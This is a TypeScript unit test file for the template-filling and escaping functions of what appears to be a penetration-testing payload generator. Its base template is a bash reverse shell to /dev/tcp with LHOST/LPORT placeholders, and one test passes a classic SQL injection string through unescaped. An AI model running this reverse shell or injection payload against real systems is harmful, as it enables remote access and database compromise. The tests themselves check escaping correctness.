import { test } from 'node:test';
import assert from 'node:assert/strict';
import {
  fill, shellEscape, sqlEscape, urlEscape, htmlEscape,
  escapeForContext, unescapeForContext
} from './fill';
import type { Template } from '../types';

const baseTemplate: Template = {
  id: 'test.fill',
  category: 'test',
  name: 'Test',
  description: 'test',
  fields: [
    { name: 'lhost', type: 'ip', label: 'LHOST', default: '127.0.0.1' },
    { name: 'lport', type: 'port', label: 'LPORT', default: '4444' },
    { name: 'shell', type: 'select', label: 'Shell', options: ['sh', 'bash'], default: 'bash' },
    { name: 'cmd', type: 'string', label: 'Cmd', default: '' },
    { name: 'note', type: 'textarea', label: 'Note', default: '' }
  ],
  template: '{{shell}} -i >& /dev/tcp/{{lhost}}/{{lport}} 0>&1',
  outputFormats: ['raw'],
  encoders: ['none'],
  escapeContext: 'shell'
};

test('structured fields inserted raw (ip/port/select)', () => {
  const out = fill(baseTemplate, { lhost: '10.0.0.1', lport: 1337, shell: 'bash' });
  assert.equal(out, 'bash -i >& /dev/tcp/10.0.0.1/1337 0>&1');
});

test('defaults used when values missing', () => {
  const out = fill(baseTemplate, {});
  assert.equal(out, 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1');
});

test('shell escaping of free-text field (quotes)', () => {
  const t = { ...baseTemplate, template: 'echo {{cmd}}' };
  const out = fill(t, { cmd: 'it\'s a "test"' });
  assert.equal(out, "echo 'it'\\''s a \"test\"'");
});

test('sql escaping doubles quotes', () => {
  const t = { ...baseTemplate, template: "SELECT '{{cmd}}'", escapeContext: 'sql' as const };
  const out = fill(t, { cmd: "O'Brien" });
  assert.equal(out, "SELECT 'O''Brien'");
});

test('url escaping percent-encodes special chars', () => {
  const t = { ...baseTemplate, template: 'q={{cmd}}', escapeContext: 'url' as const };
  const out = fill(t, { cmd: 'a b&c=d' });
  assert.equal(out, 'q=a%20b%26c%3Dd');
});

test('html escaping', () => {
  const t = { ...baseTemplate, template: '<p>{{cmd}}</p>', escapeContext: 'html' as const };
  const out = fill(t, { cmd: '<script>&' });
  assert.equal(out, '<p>&lt;script&gt;&amp;</p>');
});

test('per-field escape override forces raw (SQLi injection case)', () => {
  const t: Template = {
    ...baseTemplate,
    fields: [
      ...baseTemplate.fields,
      { name: 'inj', type: 'string', label: 'Injection', default: '', escape: 'none' }
    ],
    template: "id={{inj}}",
    escapeContext: 'sql'
  };
  const out = fill(t, { inj: "1' OR '1'='1" });
  assert.equal(out, "id=1' OR '1'='1");
});

test('NUL byte survives fill in a value (context none)', () => {
  const t = { ...baseTemplate, template: 'A{{cmd}}B', escapeContext: 'none' as const };
  const out = fill(t, { cmd: 'x\u0000y' });
  assert.equal(out, 'Ax\u0000yB');
  assert.ok(out.includes('\u0000'));
});

test('NUL byte in template literal survives', () => {
  const t = { ...baseTemplate, template: 'pre\u0000post {{lhost}}' };
  const out = fill(t, { lhost: '1.2.3.4' });
  assert.equal(out, 'pre\u0000post 1.2.3.4');
});

test('NUL byte url-encodes to %00', () => {
  const t = { ...baseTemplate, template: '{{cmd}}', escapeContext: 'url' as const };
  const out = fill(t, { cmd: 'a\u0000b' });
  assert.equal(out, 'a%00b');
});

test('unknown placeholder throws', () => {
  const t = { ...baseTemplate, template: '{{nope}}' };
  assert.throws(() => fill(t, {}), /unknown placeholder/);
});

test('url escape/unescape round-trips (incl. NUL, quotes, unicode)', () => {
  const samples = ["it's", 'a"b', 'a b&c=d', '<script>', 'back\\slash', 'x\u0000y', 'héllo→'];
  for (const s of samples) {
    const enc = escapeForContext(s, 'url');
    const dec = unescapeForContext(enc, 'url');
    assert.equal(dec, s, `url roundtrip failed for ${JSON.stringify(s)}`);
  }
});

test('shell escape/unescape round-trips for quoted values', () => {
  const samples = ["it's", 'plain', 'a b', 'x\u0000y'];
  for (const s of samples) {
    const enc = shellEscape(s);
    const dec = unescapeForContext(enc, 'shell');
    assert.equal(dec, s, `shell roundtrip failed for ${JSON.stringify(s)}`);
  }
});

test('sql escape/unescape round-trips', () => {
  const samples = ["O'Brien", "back\\slash", 'plain'];
  for (const s of samples) {
    const enc = sqlEscape(s);
    const dec = unescapeForContext(enc, 'sql');
    assert.equal(dec, s, `sql roundtrip failed for ${JSON.stringify(s)}`);
  }
});
